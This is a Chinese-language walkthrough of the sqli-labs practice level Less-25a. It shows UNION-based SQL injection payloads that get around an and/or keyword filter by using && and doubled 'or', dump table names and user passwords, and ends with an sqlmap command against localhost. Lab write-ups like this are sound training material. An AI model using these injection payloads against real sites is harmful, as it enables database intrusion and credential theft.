---
title: Sqli-labs Less-25a Writeup
date: 2026-12-03
categories: 渗透测试
tags: [Sqli-labs, SQL注入, Web, WAF绕过, 联合查询]
---


## 一、 漏洞概述
- **关卡**：Less-25a
- **漏洞类型**：数字型联合查询注入 + 关键字过滤绕过（Integer-Based Union SQL Injection with Keyword Filter）
- **注入点**：GET 参数 `id`
- **闭合方式**：无（数字型，直接拼接）
- **过滤机制**：同 Less-25，使用正则将所有的 `and` 和 `or` 替换为空。

## 二、 渗透测试过程

### 1. 探测注入类型与过滤机制
访问 Less-25a，输入 `?id=1`，页面正常。
输入 `?id=1'`，页面**没有报错**，依然正常回显。这证明该关卡是**数字型注入**，不需要单引号闭合。

测试逻辑判断：
- `?id=1 and 1=1` 报错（`and` 被过滤，语法破坏）
- `?id=1 && 1=1` 页面正常
- `?id=1 && 1=2` 页面异常

### 2. 确定字段数量
因为是数字型，直接使用 `order by`。
- **Payload**：`?id=1 order by 3 --+`
- **结果**：`order by 3` 正常，`order by 4` 报错。确认字段数为 **3**。

### 3. 联合查询爆数据
使用 `UNION SELECT`，前置条件用 `-1` 让其报错，同样需要注意 `information_schema` 和 `password` 中 `or` 的绕过。

- **获取库名**：
  ```sql
  ?id=-1 union select 1,2,database() --+
```

结果：成功回显 security。

· 获取表名（双写 or）：
  ```sql
  ?id=-1 union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security' --+
  ```
· 获取用户名和密码（双写 or）：
  ```sql
  ?id=-1 union select 1,2,group_concat(username,0x3a,passwoorrd) from users --+
  ```

## 三、 自动化利用 (SQLMap)

因为是数字型，SQLMap 处理起来非常轻松：

```bash
sqlmap -u "http://localhost/sqli-labs-master/Less-25a/?id=1" --batch --current-db
```

## 四、 通关 Payload 汇总

测试目的 Payload (GET 请求) 说明
测试逻辑 ?id=1 && 1=1 使用 && 替代 and
判断字段数 ?id=1 order by 3 --+ 确认字段数为 3
获取表名 ?id=-1 union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security' --+ or 必须双写为 oorr
获取密码 ?id=-1 union select 1,2,group_concat(username,0x3a,passwoorrd) from users --+ password 需要双写绕过
